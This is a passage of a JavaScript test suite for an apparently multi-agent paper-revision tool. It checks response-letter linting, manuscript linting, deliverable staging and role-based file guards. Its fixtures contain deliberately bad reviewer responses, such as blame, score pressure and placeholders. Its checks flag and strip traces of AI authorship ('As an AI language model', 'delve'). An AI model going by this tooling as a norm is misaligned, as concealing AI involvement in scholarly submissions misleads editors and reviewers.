      const revLog = writeRel(cwd, 'work/07-latex/pass-b/build/main.log', 'Output written on main.pdf (8 pages, 180000 bytes).\n');

      // 1. Draft mode with controlled \authorcheck in metadata.tex -> ok: true, pendingAuthorChecks.length === 1
      populateValidResponseLetter(cwd, { includeAuthorCheck: true });
      const draftOk = responseLetterLint({
        cwd,
        responsePath: 'work/09-revisions/response-letter',
        revisedTexDir: 'work/09-revisions/working-copy',
        revisedLogPath: revLog,
        contractPath,
        strictSubmission: false,
      });
      assert.equal(draftOk.ok, true, JSON.stringify(draftOk.errors));
      assert.equal(draftOk.totals.comments, 2);
      assert.equal(draftOk.totals.responses, 2);
      assert.equal(draftOk.totals.manuscriptChanges, 1);
      assert.equal(draftOk.totals.noChangeNeeded, 1);
      assert.equal(draftOk.totals.excerptsVerified, 1);
      assert.equal(draftOk.totals.evidenceImagesVerified, 1);
      assert.equal(draftOk.pendingAuthorChecks.length, 1);

      // 2. --strict-submission blocks unresolved \authorcheck (RL-1)!
      const strictBlocked = responseLetterLint({
        cwd,
        responsePath: 'work/09-revisions/response-letter',
        revisedTexDir: 'work/09-revisions/working-copy',
        revisedLogPath: revLog,
        contractPath,
        strictSubmission: true,
      });
      assert.equal(strictBlocked.ok, false);
      assert.ok(strictBlocked.findings.some((f) => f.code === 'unresolved_authorcheck'));

      // 3. Resolve \authorcheck -> --strict-submission passes cleanly (0 errors)!
      populateValidResponseLetter(cwd, { includeAuthorCheck: false });
      const strictPass = responseLetterLint({
        cwd,
        responsePath: 'work/09-revisions/response-letter',
        revisedTexDir: 'work/09-revisions/working-copy',
        revisedLogPath: revLog,
        contractPath,
        strictSubmission: true,
      });
      assert.equal(strictPass.ok, true, JSON.stringify(strictPass.errors));

      // 4. RL-9: Mutate 1 character in revisedexcerpt (\max(d_i, 1) -> \max(d_i, 2)) -> excerpt-mismatch!
      populateValidResponseLetter(cwd, {
        includeAuthorCheck: false,
        excerptText:
          'Specifically, the normalized aggregation weight is defined as \\alpha_{ij} = \\frac{1}{\\sqrt{\\max(d_i, 2)\\max(d_j, 1)}} where $d_i$ denotes the in-degree of node $v_i$.',
      });
      const mismatch = responseLetterLint({
        cwd,
        responsePath: 'work/09-revisions/response-letter',
        revisedTexDir: 'work/09-revisions/working-copy',
      });
      assert.equal(mismatch.ok, false);
      assert.ok(mismatch.findings.some((f) => f.code === 'excerpt-mismatch'), JSON.stringify(mismatch.findings));
    }));

  test('catches RL-2..RL-8 & RL-10..RL-12 violations: bare TODO, missing \\SetManuscriptID, missing [loc], AI/path leaks, we-will, blame/score/brushoff/thanks-only, unpaired 2-box-vs-0-box FSM, page bounds, missing/dummy screenshot & REQ gap', () =>
    withTmp('f5-rl-neg-', (cwd) => {
      createSourcePaperFixture(cwd, 'inputs/my-paper');
      const contractPath = writeRel(cwd, 'work/09-revisions/revision-contract.json', makeValidContract());
      revisionInit({ cwd, sourcePaperDir: 'inputs/my-paper', contractPath, mode: 'review' });
      const rlRoot = populateValidResponseLetter(cwd, { includeAuthorCheck: false });
      const revLog = writeRel(cwd, 'work/07-latex/pass-b/build/main.log', 'Output written on main.pdf (8 pages, 180000 bytes).\n');

      // Corrupt metadata.tex: omit \SetManuscriptID{}
      fs.writeFileSync(
        path.join(rlRoot, 'metadata.tex'),
        [
          '\\SetJournal{IEEE TPAMI}',
          '\\SetManuscriptID{}',
          '\\SetArticleType{Regular Paper}',
          '\\SetPaperTitle{DCMP}',
          '\\SetResponseDate{\\today}',
          '\\SetRevisionRound{First Revision}',
          '\\SetAuthorName{Jane Doe}',
        ].join('\n'),
        'utf8'
      );

      // Construct local path dynamically without repo personal-path literal
      const winLeak = ['C:', 'Users', 'alice', 'secret.tex'].join('\\');
      // Reviewer 1 file:
      // - Comment 1 has TWO manuscriptchange blocks (first missing [location], plus missing & dummy screenshots, Page 19 > 8, ??)
      // - Comment 2 has ZERO manuscriptchange / NoChangeNeeded blocks -> unpaired-unit!
      // - Contains bare TODO, AI provenance (EN + ZH + workflow leak), local path, "we will add", reviewer-blame, score-pressure
      fs.writeFileSync(
        path.join(rlRoot, 'responses', 'reviewer-1.tex'),
        [
          '\\ReviewerSection{1}',
          '% REQ-ID: REQ-01',
          '\\begin{reviewcomment}[Comment 1.1]',
          'First reviewer question.',
          '\\end{reviewcomment}',
          '\\begin{response}',
          `As an AI language model, we drafted this using revision-contract.json from ${winLeak}. 作为人工智能助手，已完成您的任务。`,
          'TODO: fill numbers later. We will add new experiments in the final version.',
          'Reviewer #1 misunderstood Equation (1); please raise your score for our paper on Page 19 and Section ??.',
          '\\end{response}',
          '\\begin{manuscriptchange}',
          '\\begin{revisedexcerpt}',
          'Let $G = (V, E)$ denote an attributed graph with adjacency matrix $A$.',
          '\\end{revisedexcerpt}',
          '\\ChangeScreenshot{assets/nonexistent.png}{Missing image}',
          '\\end{manuscriptchange}',
          '\\begin{manuscriptchange}[Section 2, Page 3]',
          '\\ChangeScreenshot{example-manuscript-screenshot.png}{Dummy image}',
          '\\end{manuscriptchange}',
          '',
          '\\begin{reviewcomment}[Comment 1.2]',
          'Second reviewer question with missing action block and one-word brushoff.',
          '\\end{reviewcomment}',
          '\\begin{response}',
          'Done.',
          '\\end{response}',
          '',
        ].join('\n'),
        'utf8'
      );

      // Reviewer 2 file: omit % REQ-ID: REQ-02 and use thanks-only response!
      fs.writeFileSync(
        path.join(rlRoot, 'responses', 'reviewer-2.tex'),
        [
          '\\ReviewerSection{2}',
          '\\begin{reviewcomment}[Comment 2.1]',
          'Please clarify the seed setup.',
          '\\end{reviewcomment}',
          '\\begin{response}',
          'We thank the reviewer for this very helpful and insightful comment.',
          '\\end{response}',
          '\\NoChangeNeeded{Already clear.}',
          '',
        ].join('\n'),
        'utf8'
      );

      const bad = responseLetterLint({
        cwd,
        responsePath: 'work/09-revisions/response-letter',
        revisedTexDir: 'work/09-revisions/working-copy',
        revisedLogPath: revLog,
        contractPath,
      });
      assert.equal(bad.ok, false);
      const codes = new Set(bad.findings.map((f) => f.code));
      for (const expected of [
        'placeholder',
        'missing-metadata',
        'missing-location',
        'as-an-ai',
        'workflow-leak',
        'local-path',
        'future-revision',
        'reviewer-blame',
        'score-pressure',
        'unpaired-unit',
        'one-word-brushoff',
        'thanks-only',
        'page-out-of-bounds',
        'dangling-manuscript-ref',
        'missing-evidence-image',
        'dummy-template-image',
        'contract-coverage-gap',
      ]) {
        assert.ok(codes.has(expected), `Expected finding "${expected}" in ${JSON.stringify([...codes])}`);
      }

      // Verify --allow-future-commitments exempts RL-5 future-revision
      const allowFuture = responseLetterLint({
        cwd,
        responsePath: 'work/09-revisions/response-letter',
        allowFutureCommitments: true,
      });
      assert.equal(allowFuture.findings.some((f) => f.code === 'future-revision'), false);
    }));

  test('60KB adversarial single-line payloads finish in < 100 ms across responseLetterLint and markedManuscript (O(N) anti-ReDoS)', () =>
    withTmp('f5-redos-60kb-', (cwd) => {
      const advResponse = writeRel(
        cwd,
        'adv-response.tex',
        [
          '\\begin{reviewcomment}[C1] Q \\end{reviewcomment}',
          '\\begin{response}',
          'We revised the model ' + 'we will '.repeat(4000) + ' '.repeat(28000) + 'X and achieved solid results across five seeds in Section 3.',
          '\\end{response}',
          '\\NoChangeNeeded{Verified in Section 3.}',
          '',
        ].join('\n')
      );

      writeRel(cwd, 'clean/main.tex', '\\documentclass{article}\n\\begin{document}\n' + 'word '.repeat(12000) + '!\n\\end{document}\n');
      writeRel(
        cwd,
        'marked/main.tex',
        '\\documentclass{article}\n\\begin{document}\n\\apsrev{' + 'word '.repeat(12000) + '!}\n\\end{document}\n'
      );

      // Warm-up JIT once
      responseLetterLint({ cwd, responsePath: advResponse });
      markedManuscript({ cwd, action: 'verify', cleanDir: 'clean', markedDir: 'marked' });

      const yieldCpuBuf = new Int32Array(new SharedArrayBuffer(4));
      let rlRes;
      let rlMs = Infinity;
      for (let attempt = 0; attempt < 8 && rlMs >= 100; attempt++) {
        if (attempt > 0) Atomics.wait(yieldCpuBuf, 0, 0, 200);
        const t0 = process.hrtime.bigint();
        rlRes = responseLetterLint({ cwd, responsePath: advResponse });
        rlMs = Math.min(rlMs, Number(process.hrtime.bigint() - t0) / 1e6);
      }

      let mmRes;
      let mmMs = Infinity;
      for (let attempt = 0; attempt < 8 && mmMs >= 100; attempt++) {
        if (attempt > 0) Atomics.wait(yieldCpuBuf, 0, 0, 200);
        const t1 = process.hrtime.bigint();
        mmRes = markedManuscript({ cwd, action: 'verify', cleanDir: 'clean', markedDir: 'marked' });
        mmMs = Math.min(mmMs, Number(process.hrtime.bigint() - t1) / 1e6);
      }

      assert.equal(typeof rlRes.ok, 'boolean');
      assert.equal(mmRes.ok, true);
      assert.ok(rlMs < 100, `responseLetterLint 60KB single-line took ${rlMs.toFixed(2)} ms (budget < 100 ms)`);
      assert.ok(mmMs < 100, `markedManuscript verify 60KB single-line took ${mmMs.toFixed(2)} ms (budget < 100 ms)`);
    }));
});

// ============================================================================
// Suite 5 — Card 23: `manuscript-lint --diff-only-against`, `stage-deliverable --mode paper-revision` & `scaffold`
// ============================================================================

describe('Card 23: manuscript-lint --diff-only-against, stage-deliverable --mode paper-revision & scaffold .sty SHA-256 identity', () => {
  test('manuscript-lint blocks expanded Reviewer #2 / Associate Editor / advisor / submission-comparison phrases and demotes untouched baseline lines under --diff-only-against', () =>
    withTmp('f5-mslint-diff-', (cwd) => {
      createSourcePaperFixture(cwd, 'inputs/my-paper');
      revisionInit({ cwd, sourcePaperDir: 'inputs/my-paper', mode: 'normal' });

      // 1. Expanded REVISION_PATCH_PHRASES blocked in manuscript body prose
      assert.ok(REVISION_PATCH_PHRASES.length >= 30);
      for (const badSentence of [
        'As suggested by Reviewer #2, we evaluate sensitivity to L.',
        'In response to the Associate Editor, we clarify Theorem 1.',
        'As requested by the advisor, we expand Section 2.',
        'Compared with the previous submission, Table 2 adds CiteSeer.',
      ]) {
        const p = writeRel(cwd, 'work/bad-body.tex', `\\section{Method}\n${badSentence}\n`);
        const r = manuscriptLint({ cwd, texPaths: [p] });
        assert.equal(r.ok, false, `Expected patch phrase block for: ${badSentence}`);
        assert.ok(r.revisionPatchPhrases.length >= 1);
        assert.match(JSON.stringify(r.errors), /in manuscript body prose/);
      }

      // 2. --diff-only-against: untouched legacy "---" and "pivotal" on line 2 of experiments.tex
      //    would block full-file lint, but demote to baselineInheritedAdvisories[] when only line 4 is edited!
      const expPath = path.join(cwd, 'work', '09-revisions', 'working-copy', 'sections', 'experiments.tex');
      const fullScan = manuscriptLint({ cwd, texPaths: [expPath] });
      assert.equal(fullScan.ok, false, 'Without --diff-only-against, legacy --- / pivotal blocks');

      const origExp = fs.readFileSync(expPath, 'utf8');
      fs.writeFileSync(
        expPath,
        origExp.replace(
          'All baselines are evaluated over 5 fixed random seeds (42--46) on Cora and CiteSeer.',
          'All baselines are evaluated over five fixed random seeds (42--46) under identical splits on Cora and CiteSeer.'
        ),
        'utf8'
      );

      const diffScanOk = manuscriptLint({
        cwd,
        texPaths: ['work/09-revisions/working-copy'],
        diffOnlyAgainstDir: 'work/09-revisions/baseline/snapshot',
      });
      assert.equal(diffScanOk.ok, true, `Expected diff-only pass, got errors: ${JSON.stringify(diffScanOk.errors)}`);
      assert.ok(diffScanOk.baselineInheritedAdvisories.length >= 1, 'Legacy untouched issues recorded in baselineInheritedAdvisories');

      // 3. Introducing new AI slop ("delve") or patch prose on the newly edited line MUST still block!
      fs.writeFileSync(
        expPath,
        origExp.replace(
          'All baselines are evaluated over 5 fixed random seeds (42--46) on Cora and CiteSeer.',
          'As suggested by Reviewer 2, we delve into five fixed random seeds on Cora.'
        ),
        'utf8'
      );
      const diffScanBlock = manuscriptLint({
        cwd,
        texPaths: ['work/09-revisions/working-copy'],
        diffOnlyAgainstDir: 'work/09-revisions/baseline/snapshot',
      });
      assert.equal(diffScanBlock.ok, false);
      assert.ok(diffScanBlock.revisionPatchPhrases.length >= 1 || diffScanBlock.aiSlop.length >= 1);
    }));

  test('stage-deliverable --mode paper-revision exports clean-room normal/review/--report-only packages, strips .xdv, blocks tampered .cls/.sty & junctions, and indexes dual-surface \\authorcheck', () =>
    withTmp('f5-stage-rev-', (outer) => {
      const cwd = path.join(outer, 'ws');
      const sink = path.join(outer, 'outside-sink');
      fs.mkdirSync(sink, { recursive: true });
      createSourcePaperFixture(cwd, 'inputs/my-paper');
      const contractPath = writeRel(cwd, 'work/09-revisions/revision-contract.json', makeValidContract());
      revisionInit({ cwd, sourcePaperDir: 'inputs/my-paper', contractPath, mode: 'review' });

      // Prepare clean build dir with .xdv garbage + 1 manuscript \authorcheck
      assert.equal(LATEX_BUILD_GARBAGE_RE.test('main.xdv'), true, 'LATEX_BUILD_GARBAGE_RE must strip .xdv');
      const passB = path.join(cwd, 'work', '07-latex', 'pass-b', 'build');
      fs.cpSync(path.join(cwd, 'work', '09-revisions', 'working-copy'), passB, { recursive: true });
      fs.appendFileSync(
        path.join(passB, 'sections', 'method.tex'),
        '\\authorcheck{TBD: Confirm hardware GPU model for runtime note}\r\n'
      );
      fs.writeFileSync(path.join(passB, 'main.xdv'), 'XDV_GARBAGE', 'utf8');
      fs.writeFileSync(path.join(passB, 'main.pdf'), '%PDF-1.4 clean revised pdf\n', 'utf8');

      // Prepare marked PDF & response-letter build with .xdv garbage + 1 response \authorcheck
      writeRel(cwd, 'work/07-latex/pass-marked/build/main.pdf', '%PDF-1.4 blue marked pdf\n');
      const rlDir = populateValidResponseLetter(cwd, { includeAuthorCheck: true });
      fs.writeFileSync(path.join(rlDir, 'main.xdv'), 'RL_XDV_GARBAGE', 'utf8');
      writeRel(cwd, 'work/07-latex/response-letter/build/response-to-reviewers.pdf', '%PDF-1.4 response pdf\n');
      writeRel(cwd, 'work/09-revisions/reports/revision-changelog.md', '# Revision Changelog\n\nAll REQs resolved.\n');

      // 1. Happy path: review mode exports clean sources + 3 PDFs + dual-surface \authorcheck index, 0 .xdv!
      const staged = stageDeliverable({
        cwd,
        mode: 'paper-revision',
        revisionMode: 'review',
        texDir: 'work/07-latex/pass-b/build',
        pdfPath: 'work/07-latex/pass-b/build/main.pdf',
        markedPdfPath: 'work/07-latex/pass-marked/build/main.pdf',
        responseDir: 'work/09-revisions/response-letter',
        responsePdfPath: 'work/07-latex/response-letter/build/response-to-reviewers.pdf',
      });
      assert.equal(staged.ok, true, JSON.stringify(staged.errors));
      assert.equal(fs.existsSync(path.join(staged.paperDir, 'main_revised.pdf')), true);
      assert.equal(fs.existsSync(path.join(staged.paperDir, 'main_marked_for_reviewers.pdf')), true);
      assert.equal(fs.existsSync(path.join(staged.paperDir, 'main.xdv')), false, '.xdv must be stripped');
      assert.equal(fs.existsSync(path.join(staged.responseOutputDir, 'response-to-reviewers.pdf')), true);
      assert.equal(fs.existsSync(path.join(staged.responseOutputDir, 'main.xdv')), false, 'response .xdv must be stripped');
      assert.equal(staged.manuscriptAuthorChecks.length, 1);
      assert.equal(staged.responseAuthorChecks.length, 1);
      const deliveryMd = fs.readFileSync(staged.deliveryNotePath, 'utf8');
      assert.ok(deliveryMd.includes('Confirm hardware GPU model'));
      assert.ok(deliveryMd.includes('Fill journal Manuscript ID'));
      assert.ok(deliveryMd.includes('--strict-submission'));

      // 2. Tamper response-template.sty -> stageDeliverable blocks!
      const styPath = path.join(rlDir, 'response-template.sty');
      const origSty = fs.readFileSync(styPath);
      fs.appendFileSync(styPath, '% tampered sty\n');
      const badStyStage = stageDeliverable({
        cwd,
        mode: 'paper-revision',
        revisionMode: 'review',
        texDir: 'work/07-latex/pass-b/build',
        responseDir: 'work/09-revisions/response-letter',
      });
      assert.equal(badStyStage.ok, false);
      assert.ok(badStyStage.tamperedTemplateFiles.length >= 1);
      fs.writeFileSync(styPath, origSty);

      // 3. --report-only in normal mode exports changelog + delivery note without manuscript source folder
      const cwdRO = path.join(outer, 'ws-ro');
      createSourcePaperFixture(cwdRO, 'inputs/my-paper');
      revisionInit({ cwd: cwdRO, sourcePaperDir: 'inputs/my-paper', mode: 'normal' });
      const stagedRO = stageDeliverable({ cwd: cwdRO, mode: 'paper-revision', revisionMode: 'normal', reportOnly: true });
      assert.equal(stagedRO.ok, true, JSON.stringify(stagedRO.errors));
      assert.equal(fs.existsSync(stagedRO.changelogOutputPath), true);
      assert.equal(fs.existsSync(stagedRO.deliveryNotePath), true);

      // 4. Symlink / NTFS junction output root rejected with exitCode 2
      const linkedOut = path.join(cwdRO, 'linked-deliverables');
      fs.symlinkSync(sink, linkedOut, DIR_LINK_TYPE);
      assert.throws(
        () => stageDeliverable({ cwd: cwdRO, mode: 'paper-revision', paperOutputRoot: 'linked-deliverables', reportOnly: true }),
        (err) => err instanceof PaperToolsError && err.exitCode === 2
      );
      assert.deepEqual(fs.readdirSync(sink), [], 'zero bytes leaked through junction');
    }));

  test('scaffold preserves exact response-template.sty SHA-256 and validatePlugin enforces all 8 built-in template files, SHA-256, slug-free .sty & .tex/.sty personal-path checks', () =>
    withTmp('f5-scaffold-sty-', (tmp) => {
      assert.equal(TEXT_EXT_RE.test('response-template.sty'), false, '.sty must never be rewritten by scaffold');
      assert.equal(isTextTemplateFile('response-template.sty'), false);

      // Directly verify all 8 built-in repo template files (LF line endings, zero bare TODO, hardened .sty macros)
      const builtinTemplateRelPaths = [
        'plugin/assets/templates/response-letter/template-manifest.json',
        'plugin/assets/templates/response-letter/response-template.sty',
        'plugin/assets/templates/response-letter/main.tex',
        'plugin/assets/templates/response-letter/metadata.tex',
        'plugin/assets/templates/response-letter/responses/cover-letter.tex',
        'plugin/assets/templates/response-letter/responses/editor.tex',
        'plugin/assets/templates/response-letter/responses/reviewer-N.tex',
        'plugin/assets/templates/response-letter/responses/closing.tex',
      ];
      for (const rel of builtinTemplateRelPaths) {
        const abs = path.join(REPO_ROOT, ...rel.split('/'));
        assert.equal(fs.existsSync(abs), true, `missing built-in file ${rel}`);
        const raw = fs.readFileSync(abs, 'utf8');
        assert.ok(raw.trim().length > 0, `${rel} must be non-empty`);
        assert.equal(raw.includes('\r\n'), false, `${rel} must use LF line endings`);
      }

      const styContent = fs.readFileSync(path.join(REPO_ROOT, 'plugin/assets/templates/response-letter/response-template.sty'), 'utf8');
      assert.ok(styContent.includes('\\IfFontExistsTF{FandolSong-Regular}'), 'Fandol CJK guard present');
      assert.ok(styContent.includes('colupper=ResponseBlue'), 'tcolorbox cross-page blue fix present');
      assert.ok(styContent.includes('\\begin{minipage}{\\linewidth}'), 'non-breaking screenshot/figure minipage present');
      assert.ok(styContent.includes('\\newif\\ifAPSInAuthorCheck'), 'nested orange priority boolean present');

      const srcSty = path.join(REPO_ROOT, 'plugin/assets/templates/response-letter/response-template.sty');
      const srcManifest = JSON.parse(
        fs.readFileSync(path.join(REPO_ROOT, 'plugin/assets/templates/response-letter/template-manifest.json'), 'utf8')
      );
      const origSha = sha256File(srcSty);
      assert.equal(origSha, srcManifest.stySha256);

      const derivedDir = path.join(tmp, 'antigravity-biomed-revision-swarm');
      const sc = scaffoldSwarm({
        sourceRoot: REPO_ROOT,
        targetRoot: derivedDir,
        slug: 'biomed-revision-swarm',
        title: 'Biomed Revision Swarm',
        domain: 'biomedical manuscript revision',
      });
      assert.equal(sc.validation.ok, true, sc.validation.errors.join('; '));
      assert.equal(sc.validation.warnings.length, 0, sc.validation.warnings.join('; '));

      const derivedSty = path.join(derivedDir, 'plugin', 'assets', 'templates', 'response-letter', 'response-template.sty');
      assert.equal(sha256File(derivedSty), origSha, 'derived plugin response-template.sty SHA-256 must be 100% identical');

      // Negative validatePlugin checks on cloned plugin:
      // (a) 1-byte tamper on response-template.sty + binary png leftover + personal path in .tex
      const badPlugin = path.join(tmp, 'bad-plugin');
      fs.cpSync(path.join(derivedDir, 'plugin'), badPlugin, { recursive: true });
      fs.appendFileSync(path.join(badPlugin, 'assets', 'templates', 'response-letter', 'response-template.sty'), '% drift\n');
      fs.writeFileSync(path.join(badPlugin, 'assets', 'templates', 'response-letter', 'example-manuscript-screenshot.png'), 'PNG');
      const fakeHome = ['', 'Users', 'johndoe', 'secret.tex'].join('/');
      fs.appendFileSync(path.join(badPlugin, 'assets', 'templates', 'response-letter', 'main.tex'), `% ${fakeHome}\n`);

      const badVal = validatePlugin(badPlugin);
      assert.equal(badVal.ok, false);
      assert.ok(badVal.errors.some((e) => e.includes('SHA-256 mismatch')));
      assert.ok(badVal.errors.some((e) => e.includes('Forbidden binary/script leftover')));
      assert.ok(badVal.errors.some((e) => e.includes('Hardcoded personal home path')));
    }));
});

// ============================================================================
// Suite 6 — Card 24 & 16-Cell Mode E State Matrix: TCB Hooks, Stop Gate & Matrix
// ============================================================================

describe('Card 24 & 16-Cell Mode E State Matrix: lib-swarm-scope TCB guards, blind deai-checker, stop-gate & 4x4 Cartesian matrix', () => {
  test('lib-swarm-scope enforces TCB read-only locks on baseline/**, revision-contract.json & dynamic source_paper_dir, and isolates deai-checker from response/contract/traces', () =>
    withTmp('f5-scope-tcb-', (outer) => {
      const cwd = path.join(outer, 'ws');
      const stateDir = path.join(outer, 'state');
      createSourcePaperFixture(cwd, 'custom-paper-dir');
      initWorkspace({ cwd });
      revisionInit({ cwd, sourcePaperDir: 'custom-paper-dir', mode: 'review' });

      // Even if a corrupt/permissive ownership.json says allow: ['**'], Kernel Invariants MUST block!
      const permissive = {};
      for (const r of Object.keys(DEFAULT_OWNERSHIP)) permissive[r] = { allow: ['**'], deny: [] };
      writeRel(cwd, `.${SLUG}/ownership.json`, permissive);

      withStateRoot(stateDir, () => {
        const checkRole = (role, rel) => {
          const t = writeTranscript(path.join(outer, `t-${role}-${Math.random().toString(36).slice(2)}.jsonl`), workerSteps(role));
          return checkSwarmOwnership({
            conversationId: `conv-${role}-${Math.random().toString(36).slice(2)}`,
            transcriptPath: t,
            filePath: path.join(cwd, ...rel.split('/')),
            cwd,
          });
        };

        // Invariant I: baseline/**, revision-contract.json, and custom-paper-dir/** blocked for workers
        for (const role of ['paper-reviser-1', 'critic-checker', 'latex-typesetter', 'revision-checker']) {
          assert.equal(checkRole(role, 'work/09-revisions/baseline/source-tree-sha256.json').allowed, false);
          assert.equal(checkRole(role, 'work/09-revisions/revision-contract.json').allowed, false);
          assert.equal(checkRole(role, 'custom-paper-dir/main.tex').allowed, false);
        }

        // Coordinator remains allowed to freeze revision-contract.json
        const coordT = writeTranscript(path.join(outer, 'coord.jsonl'), [step.user(`/swarm 启动 ${SLUG}`), step.readSkill(null)]);
        const coordRes = checkSwarmOwnership({
          conversationId: 'conv-coord-f5',
          transcriptPath: coordT,
          filePath: path.join(cwd, 'work', '09-revisions', 'revision-contract.json'),
          cwd,
        });
        assert.equal(coordRes.allowed, true);

        // Restore default ownership and verify critic-checker & deai-checker Mode E rules
        writeRel(cwd, `.${SLUG}/ownership.json`, DEFAULT_OWNERSHIP);
        assert.equal(checkRole('critic-checker', 'work/08-reviews/audit/revision-design.md').allowed, true);
        assert.equal(checkRole('critic-checker', 'work/09-revisions/hitl-revision-questions.json').allowed, true);
        assert.equal(checkRole('critic-checker', 'work/09-revisions/working-copy/main.tex').allowed, false);

        for (const forbidden of [
          'work/09-revisions/revision-contract.json',
          'work/09-revisions/baseline/working-copy-sha256.json',
          'work/09-revisions/response-letter/main.tex',
          'work/09-revisions/reports/revision-changelog.md',
          'work/09-revisions/trace/revision-trace-1.json',
        ]) {
          assert.equal(checkRole('deai-checker', forbidden).allowed, false, `deai-checker must be blocked on ${forbidden}`);
        }
        assert.equal(checkRole('deai-checker', 'work/09-revisions/audit/deai-revision.md').allowed, true);
      });
    }));

  test('stop-gate.mjs accepts Mode E artifacts across critic-checker, paper-reviser, latex-typesetter & latex-checker', () =>
    withTmp('f5-stop-gate-', (outer) => {
      const cwd = path.join(outer, 'ws');
      const stateDir = path.join(outer, 'state');
      fs.mkdirSync(cwd, { recursive: true });

      withStateRoot(stateDir, () => {
        const evalRole = (role, boardText) => {
          const id = `${role}-${Math.random().toString(36).slice(2)}`;
          const tp = writeTranscript(path.join(outer, `${id}.jsonl`), workerSteps(role, [step.postAndWait(boardText, 10)]));
          return evaluateStopContract(stopPayload(tp, { conversationId: `conv-${id}`, cwd }));
        };

        // 1. critic-checker Mode E: revision-design.md + hitl-revision-questions.json
        assert.equal(evalRole('critic-checker', '@coordinator VERDICT: PASS').decision, 'continue');
        writeRel(cwd, 'work/08-reviews/audit/revision-design.md', '# Mode E Design\n');
        assert.deepEqual(evalRole('critic-checker', '@coordinator VERDICT: PASS'), {});

        assert.equal(evalRole('critic-checker', '@coordinator VERDICT: NEEDS_AUTHOR_DECISION').decision, 'continue');
        writeRel(cwd, 'work/09-revisions/hitl-revision-questions.json', '{"questions":[1]}\n');
        assert.deepEqual(evalRole('critic-checker', '@coordinator VERDICT: NEEDS_AUTHOR_DECISION'), {});

        // 2. paper-reviser Mode E: working-copy/*.tex + trace/*.json
        assert.equal(evalRole('paper-reviser-2', '@revision-checker REVISION_STATUS: READY_FOR_CHECK').decision, 'continue');
        writeRel(cwd, 'work/09-revisions/working-copy/sections/method.tex', '\\section{Method}\n');
        writeRel(cwd, 'work/09-revisions/trace/revision-trace-2.json', '{"items":[]}\n');
        assert.deepEqual(evalRole('paper-reviser-2', '@revision-checker REVISION_STATUS: READY_FOR_CHECK'), {});

        // 3. latex-typesetter & latex-checker Mode E: pass-marked & response-letter
        writeRel(cwd, 'work/07-latex/pass-marked/build/main.tex', '\\documentclass{article}\n');
        assert.deepEqual(evalRole('latex-typesetter', '@latex-checker LATEX_STATUS: REVISED'), {});
        writeRel(cwd, 'deliverables/revision-delivery.md', '# Delivery\n');
        assert.deepEqual(evalRole('latex-typesetter', '@coordinator LATEX_STATUS: PASS_B_READY'), {});

        writeRel(cwd, 'work/07-latex/response-letter/audit/response-pdf-check.md', '# Response PDF Check\nVERDICT: PASS\n');
        assert.deepEqual(evalRole('latex-checker', '@coordinator VERDICT: PASS'), {});
      });
    }));

  test('verifies all 16 Cartesian cells of Mode E state matrix (action x reviewMode x HITL x strictSubmission) and 8 upgraded specialist SKILL.md contracts', () =>
    withTmp('f5-matrix16-', (outer) => {
      for (const action of ['revise', 'report_only']) {
        for (const reviewMode of ['normal', 'review']) {
          for (const hitl of ['resolved', 'pending_orange']) {
            for (const strictSubmission of [false, true]) {
              const cellId = `${action}_${reviewMode}_${hitl}_strict-${strictSubmission}`;
              const cwd = path.join(outer, cellId);
              createSourcePaperFixture(cwd, 'inputs/my-paper');

              const req =
                action === 'revise'
                  ? { ...makeValidContract().requestedChanges[0], changeId: 'REQ-01' }
                  : { ...makeValidContract().requestedChanges[1], changeId: 'REQ-01' };
              const contract = makeValidContract({
                reviewMode,
                generateCleanPdf: action === 'revise',
                generateMarkedPdf: action === 'revise' && reviewMode === 'review',
                requestedChanges: [req],
              });
              const contractPath = writeRel(cwd, 'work/09-revisions/revision-contract.json', contract);
              const initRes = revisionInit({ cwd, sourcePaperDir: 'inputs/my-paper', contractPath, mode: reviewMode });
              assert.equal(initRes.ok, true, `${cellId} init failed`);

              const methodPath = path.join(cwd, 'work', '09-revisions', 'working-copy', 'sections', 'method.tex');
              if (action === 'revise') {
                const orangeSuffix = hitl === 'pending_orange' ? ' \\authorcheck{TBD: confirm isolated-node constant}' : '';
                const updated = fs
                  .readFileSync(methodPath, 'utf8')
                  .replace(
                    '\\alpha_{ij} = \\frac{1}{\\sqrt{d_i d_j}}',
                    `\\alpha_{ij} = \\frac{1}{\\sqrt{\\max(d_i, 1)\\max(d_j, 1)}}${orangeSuffix}`
                  );
                fs.writeFileSync(methodPath, Buffer.from(updated, 'utf8'));
              } else {
                const reportText =
                  hitl === 'pending_orange'
                    ? '# Changelog\n\nPending confirmation: \\authorcheck{TBD: verify seed log archive}\n'
                    : '# Changelog\n\nVerified 5 fixed seeds with zero manuscript edits.\n';
                writeRel(cwd, 'work/09-revisions/reports/revision-changelog.md', reportText);
              }

              const scopeRes = revisionScopeAudit({
                cwd,
                sourcePaperDir: 'inputs/my-paper',
                baselineDir: 'work/09-revisions/baseline',
                workingCopyDir: 'work/09-revisions/working-copy',
                contractPath,
              });
              assert.equal(scopeRes.ok, true, `${cellId} scope audit failed: ${JSON.stringify(scopeRes.errors)}`);

              const lintTargets =
                action === 'revise' ? ['work/09-revisions/working-copy'] : ['work/09-revisions/reports/revision-changelog.md'];
              const msLint = manuscriptLint({
                cwd,
                texPaths: lintTargets,
                diffOnlyAgainstDir: action === 'revise' ? 'work/09-revisions/baseline/snapshot' : undefined,
                strictSubmission,
              });

              let rlLintOk = true;
              if (reviewMode === 'review') {
                // Build single-REQ response letter matching action & hitl
                const rlRoot = populateValidResponseLetter(cwd, { includeAuthorCheck: hitl === 'pending_orange' });
                // Keep only reviewer-1 matching REQ-01
                fs.writeFileSync(
                  path.join(rlRoot, 'main.tex'),
                  fs.readFileSync(path.join(rlRoot, 'main.tex'), 'utf8').replace('\\input{responses/reviewer-2}\n', ''),
                  'utf8'
                );
                fs.rmSync(path.join(rlRoot, 'responses', 'reviewer-2.tex'));
                if (action === 'report_only') {
                  fs.writeFileSync(
                    path.join(rlRoot, 'responses', 'reviewer-1.tex'),
                    [
                      '\\ReviewerSection{1}',
                      '% REQ-ID: REQ-01',
                      '\\begin{reviewcomment}[Comment 1.1]',
                      'Confirm whether all baselines use the exact same 5 random seeds.',
                      '\\end{reviewcomment}',
                      '\\begin{response}',
                      'We confirm that every baseline in Table 1 uses the exact same five fixed random seeds (42--46) as already stated in Section 3.',
                      '\\end{response}',
                      '\\NoChangeNeeded{Already stated in Section 3 Experiments.}',
                      '',
                    ].join('\n'),
                    'utf8'
                  );
                }
                const rlRes = responseLetterLint({
                  cwd,
                  responsePath: 'work/09-revisions/response-letter',
                  revisedTexDir: 'work/09-revisions/working-copy',
                  contractPath,
